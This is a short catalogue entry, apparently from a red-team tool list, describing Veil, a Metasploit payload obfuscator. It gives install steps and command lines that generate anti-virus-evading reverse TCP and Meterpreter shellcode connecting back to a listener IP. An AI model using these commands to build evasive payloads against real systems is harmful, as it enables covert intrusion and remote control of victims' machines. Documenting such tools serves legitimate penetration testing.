---
name: "Veil"
url: "https://github.com/Veil-Framework/Veil"
tagline: "Metasploit payload obfuscator"
order: 2
added: 2022-12-31
---

Veil is a tool for generating metasploit payloads that bypass common anti-virus solutions.

It can be used to generate obfuscated shellcode, see the official [veil framework blog](https://www.veil-framework.com/) for more info.

**Install: (Kali)** 

```bash
apt -y install veil
/usr/share/veil/config/setup.sh --force --silent
```

**Install: (Git)** 

```bash
sudo apt-get -y install git
git clone https://github.com/Veil-Framework/Veil.git
cd Veil/
./config/setup.sh --force --silent
```

**Usage:** 

```bash
# List all payloads (–list-payloads) for the tool Ordnance (-t Ordnance)
./Veil.py -t Ordnance --list-payloads

# List all encoders (–list-encoders) for the tool Ordnance (-t Ordnance)
./Veil.py -t Ordnance --list-encoders

# Generate a reverse tcp payload which connects back to the ip 192.168.1.20 on port 1234
./Veil.py -t Ordnance --ordnance-payload rev_tcp --ip 192.168.1.20 --port 1234

# List all payloads (–list-payloads) for the tool Evasion (-t Evasion)
./Veil.py -t Evasion --list-payloads

# Generate shellcode using Evasion, payload number 41, reverse_tcp to 192.168.1.4 on port 8676, output file chris
./Veil.py -t Evasion -p 41 --msfvenom windows/meterpreter/reverse_tcp --ip 192.168.1.4 --port 8676 -o chris
```

Veil creators wrote a nice [blog post](https://www.veil-framework.com/veil-command-line-usage/) explaining further ordnance and evasion command line usage.

![image](https://user-images.githubusercontent.com/100603074/210136422-6b17671f-8868-4747-a7fe-e75d36b99e61.png)
